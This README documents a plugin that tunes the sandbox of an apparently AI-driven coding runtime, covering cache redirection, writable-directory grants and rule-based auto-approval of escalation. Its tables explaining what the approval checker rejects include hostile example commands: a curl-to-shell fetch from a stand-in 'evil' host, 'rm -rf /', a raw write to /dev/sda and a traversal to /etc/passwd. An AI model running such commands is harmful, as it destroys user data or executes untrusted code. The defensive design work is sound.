# dsh-sandbox-tune

English | [中文](README.zh.md)

**Sandbox tuning plugin for DeepSeekRuntime (DSH)** — lets dev commands such as `go build` / `go test` / `npm install` run inside the sandbox without an escalation prompt every time.

DSH's `workspace-write` sandbox only allows writing to "workspace + `/tmp` + temp dir", while build tools keep their caches and CLI config outside the workspace — every command is refused by the kernel, so the model has to ask for `danger-full-access` escalation. That is where the prompts come from.

The plugin addresses this on three levels: **cache redirection**, **writable directory grants**, and **rule-based auto-approval of escalation**.

### Requirements

| Item | Requirement |
|---|---|
| DSH | `0.2.1-rc.2` or newer (developed and verified on `0.2.1-rc.2`) |
| Platform | macOS / Linux / Windows (capabilities differ, see [Platform support](#platform-support)) |
| Dependencies | Uses DSH's own `dsh-bash-sandbox` / `dsh-sandbox-local` / `dsh-shell` etc.; nothing extra to install |

Installed into a profile via `dsh plugin add`; follows DSH upgrades (declared as `peerDependencies`, resolved by the DSH runtime).

---

## Contents

- [The problem: where the prompts come from](#the-problem-where-the-prompts-come-from)
- [Features](#features)
- [Two modes](#two-modes)
- [Install](#install)
- [Global configuration](#global-configuration)
- [Per-session configuration](#per-session-configuration)
- [Command approval rules](#command-approval-rules)
- [Scope and precedence](#scope-and-precedence)
- [Config hot reload](#config-hot-reload)
- [Safe fallback](#safe-fallback)
- [Platform support](#platform-support)
- [Verification](#verification)
- [FAQ](#faq)
- [Known limitations](#known-limitations)

---

## The problem: where the prompts come from

DSH's file sandbox (`workspace-write`) allows writing only to three places:

```
workspace dir  +  /tmp  +  user temp dir ($TMPDIR)
```

Build tools, however, write caches outside the workspace by default:

| Tool | Default location | Inside the sandbox |
|---|---|---|
| Go build cache `GOCACHE` | `~/Library/Caches/go-build` | ❌ write denied |
| Go module cache `GOMODCACHE` | `~/gvm/.../pkg/mod` | read ✅ / write ❌ |
| npm `NPM_CONFIG_CACHE` | `~/.npm` | ❌ write denied |
| Cargo `CARGO_HOME` | `~/.cargo` | ❌ write denied |

So every build command is refused by the kernel (macOS Seatbelt: `Operation not permitted`) and the model has to ask for `danger-full-access` escalation — that is where the prompts come from.

Measured comparison (same sandbox):

```
GOCACHE=~/Library/Caches/go-build  go build ./...   → exit 1 (operation not permitted)
GOCACHE=$TMPDIR/dsh/go-build       go build ./...   → exit 0 ✅
```

## Features

The plugin targets four kinds of prompts, ordered by share (based on 517 historical approvals on the author's machine):

| Cause of prompt | Share | Plugin's answer |
|---|---|---|
| Build caches (Go etc.) can't be written | 28% | cache redirection / in-place grant |
| Writing user config outside the workspace (`~/.config` etc.) | 27% | user-level directory presets |
| `gh` reading the keychain | 19% | ❌ not supported (not a file path issue) |
| Writing `~/.dsh` profile config | 11% | partial (can be granted via `sandboxRoots`) |
| Everything else (process management, cleanup, …) | 15% | ❌ not a good fit for allowlisting |

### Three capability modules

| Module | What it does | Scope |
|---|---|---|
| **Cache handling** | redirect pure caches, or grant the real cache directories | global + session |
| **Writable directory grants** | add user-level directories to the sandbox allowlist | global + session |
| **Command approval** | auto-approve sandbox escalation by rule | **global only** |

## Two modes

`mode` decides how caches are handled. **Configure it in one place only — on the executor (`sandbox-tune-bash`)**; the provider follows automatically.

| Mode | Approach | Shares cache with the terminal | Backend requirement |
|---|---|---|---|
| **`redirect`** (default) | env vars point pure caches at `$TMPDIR/dsh` | ❌ separate copies | any backend |
| **`in-place`** | paths unchanged; the real cache dirs are granted write access | ✅ fully shared | Seatbelt / bwrap |

**Why `redirect` is the default**: it only relies on environment variables, works on every platform, and needs no sandbox support for adding allowlist entries.

**When to use `in-place`**: when you want to share the same cache with your normal terminal (no cold start, no duplicate disk usage). The price is dependence on the sandbox backend — when unsupported it falls back to `redirect` automatically.

### A distinction that matters

Caches come in two kinds with **completely different redirectability**:

| Kind | Examples | What happens if lost | How it is handled |
|---|---|---|---|
| **Pure cache** (`cache`) | `GOCACHE`, `NPM_CONFIG_CACHE`, `PIP_CACHE_DIR` | just slower | may be redirected |
| **Dependency store** (`store`) | `GOMODCACHE`, `CARGO_HOME` | **build fails immediately** | in-place grant only |

Pointing `GOMODCACHE` at an empty directory makes `go build` fail with "module not found" — **worse than the prompt**. So `redirect` only touches `cache` kinds; `store` kinds are granted only in `in-place`.

## Install

The prebuilt tarball is recommended (no source build, works right away):

```sh
dsh plugin --profile web add https://github.com/kennethfan/dsh-sandbox-tune/releases/latest/download/dsh-sandbox-tune.tgz
```

You can also install from git (builds from source; the first install is slower):

```sh
dsh plugin --profile web add github:kennethfan/dsh-sandbox-tune
```

After installing, **restart DSH**. The plugin's own `cordis.patch.yml` disables the base `bash-sandbox` / `pwsh-sandbox` / `sandbox` rows and replaces them with its own implementation (services with the same name can't be registered twice, so the original rows must be disabled).

> **Why the tarball is recommended**: `dsh plugin add` triggers `allowBuilds` build approval for npm / git sources; the tarball is prebuilt and skips that step.

### Developing from source

Point `link:` at a local directory while developing; restart DSH after changes:

```sh
git clone https://github.com/kennethfan/dsh-sandbox-tune.git
dsh plugin --profile web add link:$PWD/dsh-sandbox-tune
```

## Global configuration

Global configuration applies to all sessions. There are two ways to change it: **the GUI** (recommended) or editing YAML directly.

**Neither needs a DSH restart** — the plugin watches `cordis.patch.yml` and reloads the config automatically (see [Config hot reload](#config-hot-reload)).

### Using the GUI

**Where**: bottom of the left sidebar → **Settings** → **Sandbox Tune** in the navigation.

![Global settings: executor card](assets/global1.png)

The page has a blue **Global** badge at the top stating that this page edits global configuration:

> This page edits the global configuration and applies to all sessions. To change only the current session, use the “Sandbox Tune” button next to the session title, or type `/sandbox-tune`.

**Card 1: executor** (`sandbox-tune-bash`)

Decides where caches are written.

| Control | Field | Meaning |
|---|---|---|
| Enabled | `enabled` | when off, falls back to the native executor |
| Mode | `mode` | `redirect` (relocate) / `in-place` (grant in place) |
| Cache root | `cacheRoot` | redirect mode only; empty → `$TMPDIR/dsh` |
| Tool presets | `presets` | pick go / npm / bun / pip / cargo |

The "Cache root" label says "redirect mode only" — it has no effect with `in-place`, where paths stay as they are. A live line below explains the current mode.

**Card 2: command approval**

![Global settings: command approval rules](assets/global2.png)

| Control | Field | Meaning |
|---|---|---|
| Mode | `autoApproveMode` | `off` / `exact` / `safe-args` |
| Rule list | `autoApproveCommands` | add one per line; `×` on the right removes a row |

Rules are maintained with an input + Add button; Enter also adds. Added rules are shown as table rows, long ones are ellipsized (hover for the full text). The input is disabled when the mode is `off`.

**Card 3: sandbox provider**

![Global settings: provider card](assets/global3.webp)

Appends the real cache directories and user-level directories to the sandbox writable allowlist.

| Control | Field | Meaning |
|---|---|---|
| Enabled | `enabled` | when off, the sandbox boundary is untouched |
| Auto-detect paths | `autoDetect` | run read-only commands such as `go env` to find real paths |
| Tools to detect | `presets` | pick the tools to probe |
| User-level dirs | `userDirs` | tick to allowlist; each item shows benefit and risk |

**Saving**: changes are written immediately; there is no Save button. To discard, use **Open config file** at the top right to edit YAML directly, or reload the page.

> The controls reflect the current values. In the screenshot above `~/.cache` is ticked and `~/.config` is not — that is the current grant state.

### Editing YAML directly

Configuration lives in the profile's `cordis.patch.yml`. The complete fields for the three cards:

#### Executor (`sandbox-tune-bash`)

```yaml
- id: sandbox-tune-bash
  name: 'dsh-sandbox-tune/executor'
  config:
    enabled: true
    mode: redirect            # redirect | in-place
    cacheRoot: ''             # redirect only; empty → $TMPDIR/dsh
    presets: [go, npm, bun, pip]
    env: {}                   # extra/overriding env vars
    autoApproveMode: off      # off | exact | safe-args
    autoApproveCommands: []
```

| Field | Default | Meaning |
|---|---|---|
| `enabled` | `true` | master switch; `false` falls back to the native executor |
| `mode` | `redirect` | see [Two modes](#two-modes) |
| `cacheRoot` | `$TMPDIR/dsh` | redirect mode only; `~` supported |
| `presets` | `['go']` | which tool cache presets are enabled |
| `env` | `{}` | extra or overriding env vars, highest priority |
| `autoApproveMode` | `off` | command approval mode, see [Command approval rules](#command-approval-rules) |
| `autoApproveCommands` | `[]` | command approval rules |

> **Where to put `cacheRoot`?** The default lives under `$TMPDIR`: it is writable without extra grants, but macOS periodically cleans the temp dir, so the first build after a restart starts cold. For persistence use a path inside the workspace (e.g. `cacheRoot: .dsh/cache`, add it to `.gitignore`), or switch to `in-place`.

#### Provider (`sandbox-tune-provider`)

```yaml
- id: sandbox-tune-provider
  name: 'dsh-sandbox-tune/provider'
  config:
    enabled: true
    autoDetect: true          # auto-detect real paths
    presets: [go, npm, bun, cargo]
    sandboxRoots: []          # extra dirs added by hand
    userDirs: []              # user-level dir presets; none by default
```

| Field | Default | Meaning |
|---|---|---|
| `enabled` | `true` | `false` leaves the sandbox untouched |
| `autoDetect` | `true` | probe real paths via `go env` / `npm config get cache` etc. |
| `presets` | `['go']` | which tools to probe |
| `sandboxRoots` | `[]` | extra dirs added by hand, `~` supported |
| `userDirs` | `[]` | user-level dir presets, see below |

### Why auto-detection matters

On the author's machine Go is managed by gvm: `GOMODCACHE` is `~/.gvm/pkgsets/go1.26.0/global/pkg/mod`, while a static default would guess `~/go/pkg/mod` — **a wrong guess grants a directory that doesn't exist, i.e. no grant at all**.

Probe commands (all read-only, run on the Host side, not restricted by the sandbox):

| Preset | Probe command |
|---|---|
| `go` | `go env GOCACHE` / `go env GOMODCACHE` |
| `npm` | `npm config get cache` |
| `bun` | `bun pm cache` |
| `pip` / `cargo` | none, static defaults |

On probe failure it falls back to the static default; one failing tool doesn't affect the others.

### User-level directory presets

| Preset | Directory | Benefit | Risk |
|---|---|---|---|
| `user-config` | `~/.config` | CLI config dir, the most common source | read/write all CLI configs |
| `user-cache` | `~/.cache` | shared cache (npm/pip/bun) | low; cache can be tampered with |
| `user-data` | `~/.local/share` | application data | can modify app data, incl. databases |
| `user-state` | `~/.local/state` | runtime state and logs | low; can be forged |

**All off by default**: widening the write boundary has a cost, so it must be ticked explicitly.

> `user-cache` deliberately does **not** use macOS `~/Library/Caches`: that is a system-level cache (5.9 GB measured on the author's machine, incl. Docker / AndroidStudio / CloudKit), far beyond "tool caches". Only the XDG-style `~/.cache` is used.

## Per-session configuration

Different sessions on the same machine can have different settings: looser while experimenting, tighter when touching production code.

### Entry 1: the session header button

Next to the session title there is a **Sandbox Tune** button:

![Sandbox Tune button in the session header](assets/session1.png)

Clicking it opens a Modal that affects the current session only:

![Per-session settings modal](assets/session2.png)

The description at the top spells out the scope rules:

> Affects this session only. List fields (presets / dirs / env vars) are **merged on top of** the global values, not replaced; scalar fields (mode / cache root) **replace** the global value. Clearing returns to the global values.

**8 editable fields**, two-column layout, each annotated with its config key:

| Field | Control | Notes |
|---|---|---|
| Mode `mode` | two-way toggle | redirect / in-place |
| Enabled `enabled` | two-way toggle | on / off |
| Cache root `cacheRoot` | text box | submit with Enter |
| Tool presets `presets` | list + add | comma-separated also accepted |
| User dirs `userDirs` | list + add | same |
| Extra writable dirs `sandboxRoots` | list + add | absolute paths |
| Extra env vars `env` | list + add | `KEY=VALUE` |
| Auto-detect paths `autoDetect` | two-way toggle | on / off |

### Where the displayed values come from

Each field has a source tag on the right:

- blue **This session** = overridden by the session
- grey **Inherited** = uses the global value

Even without an override the **currently effective value** (the inherited global value) is shown rather than an empty field — otherwise it looks like the config was lost.

Long inherited lists (more than 2 items) are collapsed into a one-line summary + "Show N items"; expanded they can be collapsed again. The global `presets` may hold a dozen entries and rendering all of them would make the modal huge. Lists overridden by the session are not collapsed — they were just set and must stay visible.

> **The displayed values come from browser cache**, not from the Host. Reason: the Host has no API to query session overrides — `command()` returns only `{matched}`, and `settings.describe` returns global values. So they are cached in `sessionStorage` per sessionId.
>
> This is **UI cache, not real state sync**:

| Scenario | UI shows | Actually effective |
|---|---|---|
| Switching sessions in the same browser | ✅ correct | ✅ correct |
| Reloading the page | ✅ kept | ✅ kept |
| Another device / cleared cache | ❌ empty | ✅ still effective |
| Restarting DSH | ⚠️ stale value | ❌ no longer effective |

Trust the output of "View current" — that value comes from the Host and is real.

**List field interaction**: type in the input and press Enter (or click Add) → added items appear as table rows, each with `×` to delete. Duplicates are ignored. An empty list shows "No entries yet".

**Bottom actions**:

| Button | Action |
|---|---|
| View current | prints the effective config into the session flow, **marking whether each value comes from the session or the global config** |
| Clear overrides | clears all overrides of this session, back to the global config |

The modal also carries a **Global only** note explaining that the two command approval fields cannot be set per session.

**Closing**: the `×` at the top right, clicking the backdrop, or `Escape`.

> Every add/remove is **submitted to the Host immediately**; there is no Save button. That keeps the UI and the real config in sync — local staging would make you believe you changed something when you didn't.

### Entry 2: slash command

```
/sandbox-tune                                  show the effective config for this session
/sandbox-tune set mode in-place                change the mode
/sandbox-tune set presets go,npm               change presets
/sandbox-tune set cacheRoot /tmp/my-cache      change the cache root
/sandbox-tune set env A=1,B=2                  add env vars
/sandbox-tune reset                            clear this session's overrides
```

### Command syntax

| Value type | Syntax | Example |
|---|---|---|
| string | as is (spaces allowed) | `set cacheRoot /Users/k/Library/Application Support/x` |
| boolean | `true` / `false` | `set enabled false` |
| array | comma-separated | `set presets go,npm,bun` |
| object | `KEY=VALUE`, comma-separated | `set env A=1,B=2` |

Invalid values are rejected before writing — no half-written config is left behind.

### Fields that cannot be set per session

`autoApproveMode` and `autoApproveCommands` are **global only**:

they widen access to `danger-full-access`. If they could be set per session and were carried over by a fork or a restored session, you might not remember days later that the session had loose rules.

Writing them per session fails immediately (not "stored but ignored" — the latter is harder to debug).

### Where overrides live

An in-process Map keyed by sessionId. **After a process restart the global config is back** — that direction of degradation is safe; loose settings are never kept accidentally.

## Command approval rules

Some prompts cannot be solved by widening paths (the command needs to write anywhere outside the workspace). The plugin offers **command-level auto-approval**, but the security boundary must be stated clearly.

### What it allows

Auto-approval grants `danger-full-access` **escalation** — the whole command then runs outside the file sandbox. And a bash command is an arbitrary shell program:

```
go build ./...                        ← the one you want to allow
go build ./... && rm -rf ~/Documents  ← dangerous, same prefix
```

So there is **no prefix wildcard** — only two modes:

| Mode | Rule | Security | Practicality |
|---|---|---|---|
| `off` (default) | never allows | — | — |
| `exact` | command **character-for-character identical** to a rule (surrounding whitespace ignored) | highest | low |
| `safe-args` | split on `&&` `||` `;` `|`, **every segment must match a rule**; redirections and command substitution are rejected outright | medium-high | higher |

`safe-args` vs `exact`: the former allows different arguments (`go build` rule matches `go build ./...`), the latter requires an exact match.

### How safe-args decides

First a lexer splits tokens, then three steps.

**What the lexer does**

`lib/shell-lexer.js` (zero dependencies) splits the command line into tokens, handling quotes and escapes properly:

| Input | Handling |
|---|---|
| `git commit -m "fix: a && b"` | `&&` is inside quotes — **string content**, no split |
| `echo "a; b"` | same |
| `echo 'x > y'` | everything inside single quotes stays as is |
| `code=$(curl ...)` | recognised as a SUBST token |
| `echo $((1+2))` | recognised as an ARITH token (**not** command substitution) |
| `git push 2>&1` | the redirection is its own token, target included |

Earlier versions used `String.split()`, which mis-split separators inside quotes and rejected common lines like `git commit -m "fix: a && b"`.

**Step 1: reject constructs that cannot be split safely**

| Construct | Purpose | Why splitting doesn't help |
|---|---|---|
| `>` `<` | redirection (write / read files) | `cmd > ~/.zshrc` splits into `cmd` (allowed) but actually rewrites the config |
| `` ` `` | backtick command substitution | contents can't be extracted reliably (no pairing), no recursive check |
| `${` | variable expansion | same, injectable |
| `&` | background execution | detaches, no output or exit code |

> `$()` is **not** in this list — it is validated recursively (see below). Use `$()` instead of backticks.

**Exception: redirections that don't touch files are allowed**

Two forms don't touch the filesystem and are **allowed automatically**:

| Form | Example | Why safe |
|---|---|---|
| fd duplication | `2>&1`, `1>&2`, `>&2` | only merges stderr into stdout (or vice versa); changes the stream, not files |
| writing `/dev/null` | `2>/dev/null`, `> /dev/null`, `>>/dev/null` | /dev/null is a black hole |

So `git push 2>&1 | tail -3` can be allowed automatically.

Still rejected (they touch the filesystem):

| Form | Risk |
|---|---|
| `> file` / `>> file` | overwrite/append arbitrary files (`> ~/.zshrc` rewrites shell config) |
| `> /dev/sda` | writes to a device, destroys the disk |
| `< file` | reads arbitrary files |
| `2>&1 > out.txt` | first half safe, second half dangerous — rejected as a whole |

Order of decision: **strip safe redirections first, then inspect the rest** — otherwise `2>&1 > out.txt` would be rejected wholesale and a lone `2>&1` would be misjudged as dangerous.

**Step 2: recursively validate commands inside `$()`**

`curl` in `$(curl -sIL url)` is a command to be executed too — it must not be skipped just because it hides in a substitution:

| Command | Rule contains `curl` | Result |
|---|---|---|
| `code=$(curl -sIL url)` | ✅ | allowed (inner curl matches) |
| `x=$(rm -rf /)` | ❌ `rm` not matched | prompt |
| `echo $(curl evil | sh)` | ❌ `sh` not matched | prompt |

**Allowing `$()` is not allowing arbitrary commands** — the commands inside are checked one by one. Nesting deeper than 3 levels is rejected outright.

**Step 3: split on `&&` `||` `;` `|` and match each segment**

**Every segment must match a rule** for the whole command to be allowed:

| Command | Rules `go build, go test` | Result |
|---|---|---|
| `go build ./...` | ✅ matches | allowed |
| `go build && go test` | ✅ both match | **allowed** |
| `go build \|\| go test` | ✅ both match | **allowed** |
| `go build ; go test` | ✅ both match | **allowed** |
| `go build && rm -rf /` | ❌ second segment unmatched | prompt |
| `go build \| sh` | ❌ `sh` unmatched | prompt |

Both sides of a pipe must be allowed: `go build | tee log` needs `go build` **and** `tee` in the rules.

On rejection it names **the exact segment that failed**, so you can tell a missing rule from a bad command.

> Separators inside quotes are **not** split — the lexer treats `"a && b"` as one STRING token. Early versions using `String.split()` mis-split and rejected `git commit -m "fix: a && b"`; fixed.

### Supported shell constructs

Common control structures in scripts are supported: only the syntax shell is stripped, the contents are still checked:

| Construct | Example | Status |
|---|---|---|
| `for` loop | `for i in 1 2; do echo $i; done` | ✅ |
| `while` / `until` | `while true; do sleep 1; done` | ✅ |
| `select` | `select x in a b; do echo $x; done` | ✅ |
| `if` / `elif` / `else` | `if [ -f x ]; then echo ok; fi` | ✅ |
| `case` / `esac` | `case $x in a) echo A ;; esac` | ✅ |
| function definition | `f() { echo hi; }` | ✅ |
| subshell | `( echo hi )` | ✅ |
| brace group | `{ echo hi; }` | ✅ |
| command substitution | `code=$(curl ...)` | ✅ recursive check |
| arithmetic expansion | `echo $((1+2))` | ✅ not a substitution |
| array assignment | `a=(1 2 3)` | ✅ |
| variable assignment | `x=$(date)` / `x=1` | ✅ |

**Built-in allowances** (no rule needed, side-effect free):

| Command | Note |
|---|---|
| `true` / `false` / `:` | only return an exit code |
| `break` / `continue` | only affect loop control |

**Deliberately rejected**:

| Construct | Reason |
|---|---|
| background `cmd &` | detaches, no output or exit code |
| here-doc `<<EOF` | multi-line, static analysis can't find the boundary |
| process substitution `<(cmd)` / `>(cmd)` | executes content, needs extra recursive design |
| backticks `` `cmd` `` | contents can't be extracted reliably; use `$(cmd)` |

> **Strip the shell only, never skip the content.** `f() { rm -rf /; }` yields `rm -rf /` and is rejected; same for `case x in a) rm -rf / ;; esac`. The security boundary is unchanged.

### Why redirections ignore the target path

`>` `<` are never allowed, **even if the target directory is writable**:

```
go build > ./out.log      → not allowed
go build > /tmp/out.log   → not allowed
go build < ./input.txt    → not allowed
```

Because **two different layers must not be mixed**:

| Layer | Decided by | Responsible |
|---|---|---|
| May this path be written | sandbox allowlist | `sandboxRoots` / `userDirs` |
| Does the command need escalation | command content | command approval rules |

If rules tried to judge "is the target directory writable", they would have to parse the command and extract the target path — and redirection targets can be written in arbitrarily many forms:

```
go build > ./out.log
go build > ../out.log
go build > /tmp/../etc/passwd
go build > $(echo /tmp)/out.log
```

A wrong judgement means allowing arbitrary file writes.

#### This doesn't add extra prompts

A redirection itself **does not trigger approval**. An approval request is produced only when the target is really refused by the sandbox:

```
go build > /tmp/r1.log    → succeeds directly, no approval (/tmp is writable anyway)
go build > ~/x.log        → refused → approval → rule doesn't allow → prompt
```

So not allowing redirections in rules doesn't add a prompt to commands that would have passed anyway.

#### To make a directory writable, grant the directory

| Approach | Effect | Granularity |
|---|---|---|
| add the dir to `sandboxRoots` / `userDirs` | writes no longer refused → **no prompt at all** | that directory is writable |
| allow the redirecting command in rules | still matched per command, and the path can't be judged | that command may run |

**Granting the directory is the right answer** — the granularity is "this directory is writable", much more precise than "this command may run", and it doesn't break when the command is spelled differently.

### Rule matching details

| Rule | Matches | Doesn't match |
|---|---|---|
| `go build` | `go build`, `go build ./...`, `go build -v` | `go buildx`, `gofmt` |
| `go test ./internal/...` | the exact command only | `go test ./other/...` |

A rule must be followed by **whitespace** to match, so `go` doesn't match `google-chrome`.

### Config example

```yaml
- id: sandbox-tune-bash
  config:
    autoApproveMode: safe-args
    autoApproveCommands:
      - go build
      - go vet
      - go test
```

### Only for sandbox escalation

One of the conditions is that the approval reason starts with `escalate sandbox to`. All other approvals (hook permission requests etc.) go back to the original chain untouched.

### Every approval is logged

```
sandbox-tune: auto-approved escalation "go build ./..." (rule "go build")
```

Required for auditing, not optional.

## Scope and precedence

### Precedence

```
session override  >  global config  >  built-in defaults
```

Decided per field, not as a whole block. E.g. if a session only changed `mode`, the other fields still use global values.

### Merge or replace

| Field | Session-level behaviour |
|---|---|
| `presets` / `userDirs` / `sandboxRoots` | **merge** (dedup, global first) |
| `env` | **merge by key** (session wins on the same key) |
| `mode` / `enabled` / `cacheRoot` / `autoDetect` | **replace** (scalars have no merge) |

E.g. global `sandboxRoots: [/A]`, session adds `/B` → effective `[/A, /B]` — both writable.

> **Inherent limitation of merging**: a session cannot "remove" a global item. To remove it you have to edit the global config. That is the trade-off accepted with merge semantics (compared to replace-all, merging is more intuitive and doesn't silently drop global grants).

### Field scope table

| Field | Global | Session | Session semantics |
|---|---|---|---|
| `mode` | ✅ | ✅ | replace |
| `enabled` | ✅ | ✅ | replace |
| `cacheRoot` | ✅ | ✅ | replace |
| `autoDetect` | ✅ | ✅ | replace |
| `presets` | ✅ | ✅ | merge |
| `userDirs` | ✅ | ✅ | merge |
| `sandboxRoots` | ✅ | ✅ | merge |
| `env` | ✅ | ✅ | merge |
| `autoApproveMode` | ✅ | ❌ | — |
| `autoApproveCommands` | ✅ | ❌ | — |

## Config hot reload

After editing the config file **no DSH restart is needed**. The plugin watches `cordis.patch.yml`, re-reads this plugin's config section and rebuilds the config object.

### What is hot

| Change | Hot | Note |
|---|---|---|
| rules (`autoApproveCommands`) | ✅ | effective for the next command |
| mode (`mode`) | ✅ | |
| presets, dirs (`presets` / `sandboxRoots` / `userDirs`) | ✅ | |
| switches (`enabled` / `autoDetect`) | ✅ | |
| enable/disable the plugin, add/remove loader rows | ❌ **restart** | loads new modules; cannot be hot-swapped |
| plugin source (`.js`) | ❌ **restart** | same |

### Relation to the settings page

Hot reload only changes **the config the executor actually uses**; it doesn't push UI updates. The settings page displays `entry.fiber.config`, and `describe()` reads that object live on every call (no cache), so **the next time you open the settings page you see the latest values**.

The two don't interfere:

| Action | Effect |
|---|---|
| edit the file | hot reload; the executor uses the new values at once |
| save in the settings page | writes the file → same hot reload |

> **Concurrent edits**: if someone edits the file externally while the settings page is open, saving fails with a revision mismatch (`SettingsConflictError`). Reopen the settings page and retry. That's optimistic concurrency control, not a bug.

### Old config is kept on failure

A bad config doesn't break the plugin:

| Case | Behaviour |
|---|---|
| YAML syntax error | the last valid config is kept; a warning is logged |
| invalid field value (e.g. `mode: bogus`) | same |
| the row is deleted or disabled | config untouched (that case needs a restart anyway) |

This is intentional: a typo must not silently remove your sandbox protection.

### Why not use DSH's HMR

DSH's `dsh-hmr` does watch the profile patch file, but it has a hard check in its constructor:

```js
if (!this.ctx.loader.internal) throw new Error("--expose-internals is required for HMR service")
```

and `dsh web` doesn't pass `--expose-internals` by default (nor can it be passed via `NODE_OPTIONS` — Node refuses). Measured: even starting manually with `node --expose-internals bin.js`, config changes still didn't trigger a reload.

Rather than depend on a chain that needs a launch flag and Node internals, the plugin watches for itself: just `fs.watch`, no internals, and a failure only affects this plugin.

### Implementation notes

- **Watch the parent directory**, not the file: editors save atomically (unlink + create), watching the file loses events.
- **Content dedup**: `fs.watch` may fire for unchanged content; filter by comparing with the last text.
- **300 ms debounce**: editors emit several events per save; merge them.
- **No YAML library**: plugins installed with `link:` don't resolve back into the profile's `node_modules`, so `import 'yaml'` fails at runtime with `ERR_MODULE_NOT_FOUND` (measured; the startup log said `failed to import` and the plugin never activated). Instead: indent-based scanning + a tiny scalar parser; config values have a limited shape, so it's enough and zero-dependency.
- **Don't call `fiber.update()` to sync config**: it ends up in `this.restart()` (see cordis `Fiber.update`, the waterfall ends in restart), and restart destroys and recreates the watcher, possibly re-triggering. Instead assign `fiber.config` directly — swap the reference, `state` stays active, no lifecycle runs.

## Safe fallback

`in-place` depends on the backend's ability to add write allowlist entries:

| Backend | Supported | Why |
|---|---|---|
| macOS Seatbelt | ✅ | append `(allow file-write* (subpath ...))` |
| Linux bwrap | ✅ | append `--bind` |
| Linux Landlock | ❌ | grants are assembled inside the versioned launcher; can't be injected from outside |
| Windows ACL | ❌ | grants are SIDs (`--write-sid`), the provider materialises ACEs internally |

When the backend doesn't support it the executor **falls back to `redirect`** automatically instead of stopping in a "neither granted nor redirected" state — there the cache is still not writable and the build fails, worse than a prompt.

## Platform support

| Capability | macOS | Linux | Windows |
|---|---|---|---|
| `redirect` mode | ✅ | ✅ | ✅ |
| `in-place` mode | ✅ | ✅ | ❌ falls back |
| command approval | ✅ | ✅ | ✅ |
| user dir presets | ✅ | ✅ | ✅ |

### Platform path conventions

| Purpose | macOS | Linux | Windows |
|---|---|---|---|
| cache root | `$TMPDIR/dsh` | `/tmp/dsh` | `%TEMP%\dsh` |
| config dir preset | `~/.config` | `~/.config` | `%APPDATA%` |
| cache dir preset | `~/.cache` | `~/.cache` | `%LOCALAPPDATA%` |
| app data preset | `~/.local/share` | `~/.local/share` | `%LOCALAPPDATA%` |

### How the platform branch is chosen

`cordis.patch.yml` disables both `bash-sandbox` and `pwsh-sandbox` (both register `ctx.shell`), and the plugin takes over per platform:

```js
const SandboxExecutorBase = process.platform === 'win32'
  ? SandboxPwshExecutor   // Windows runs PowerShell
  : SandboxBashExecutor   // everything else runs bash
```

Inheriting the bash version everywhere would make Windows run `bash -c`, and Windows usually has no bash — that would break the feature, worse than not supporting it.

## Verification

```sh
# unit tests (pure functions, any environment)
node --test test/*.test.mjs

# integration tests (the last one needs a process not itself sandboxed)
node test/integration.mjs
```

The last integration test runs `go build` in a real sandbox. **When run inside a DSH session**, the test process is itself confined by Seatbelt and can't nest `sandbox-exec`, so that test is marked SKIP with the reason — rerun it in a normal terminal.

## FAQ

### `git push` keeps prompting although `git` is in the rules

**Rules are about "may this be escalated", not "can credentials be read".**

HTTPS remote credentials live in the macOS keychain (a mach service), and the sandbox blocks such access:

```sh
git credential fill
# → fatal: could not read Username for 'https://github.com': Device not configured
```

And command approval only engages when the approval reason is a sandbox escalation (`escalate sandbox to ...`). A failed credential read is not a file sandbox refusal and **produces no escalation request**, so the rule never gets a chance.

**Fix: use an SSH remote.**

```sh
git remote set-url origin git@github.com:<owner>/<repo>.git
```

`~/.ssh/id_rsa` is a normal file; reads are unrestricted in `workspace-write`, so SSH auth works.

Verify (inside the sandbox, no escalation):

```sh
ssh -T git@github.com          # → Hi <user>! You've successfully authenticated
git fetch origin               # → exit 0
```

> Adding `~/.ssh` or the keychain path to `sandboxRoots` **doesn't help** — mach services are not file paths and the allowlist can't cover them.

### `gh` says "token invalid" or claims you are not logged in

Same root cause: `gh` stores its token in the keychain too. It can't be read inside the sandbox, hence the false "not logged in".

**Don't log in again** (the token is fine). Either escalate that call, or pass the token via the `GH_TOKEN` environment variable.

### `~/xxx` in extra writable dirs doesn't work

Before v0.1.7 `sandboxRoots` didn't expand `~`: `~/.gradle` was treated as a relative directory named `~` (nonexistent), so the allowlist got nothing.

**Upgrade to v0.1.7 or newer.** To check whether you hit this:

```js
// print extraRoots after the provider mounts
// before the fix: ["~/.gradle"]
// after the fix:  ["/Users/kenneth/.gradle"]
```

Related: `cacheRoot` and `userDirs` always expanded `~`; only `sandboxRoots` missed it.

### Config change has no effect

| What changed | What's needed |
|---|---|
| config file (`cordis.patch.yml`) | hot reload, effective within a second |
| plugin source (`.js`) | **restart DSH** |
| enable/disable plugin | **restart DSH** |

If the config file changed but nothing happened, first check that the process started after the file was modified:

```sh
ps -o lstart= -p $(lsof -nP -iTCP:3080 -sTCP:LISTEN | tail -1 | awk '{print $2}')
stat -f "%Sm" cordis.patch.yml
```

### Settings page save fails

The file was changed externally while the settings page was open → revision mismatch → `SettingsConflictError`. **Reopen the settings page and retry.** Optimistic concurrency control, not a bug.

### `go mod tidy` / `go get` still fail

They need to write `GOMODCACHE`, and dependency stores are **never redirected** (pointing at an empty dir makes the build unable to find modules). Switch to `in-place`, or approve them once individually.

## Known limitations

- Only handles **file writes**. `gh` reading the keychain is mach port access, `open` is LaunchServices — not file paths; the allowlist can't fix those.
- In `redirect` mode `go mod tidy` / `go get` still fail because they write `GOMODCACHE`; switch to `in-place` or approve once.
- `in-place` grants are **whole-directory writable**. Granting `GOMODCACHE` means sandboxed processes can modify your module cache — weigh it yourself.
- Session overrides **do not survive a process restart**.
- With merge semantics a session cannot remove global items.
- Injection applies to all commands (not decided by command content), because deciding which tool a piece of shell syntax ends up calling is unreliable (`make test`, `./build.sh` may all contain go).

## License

MIT
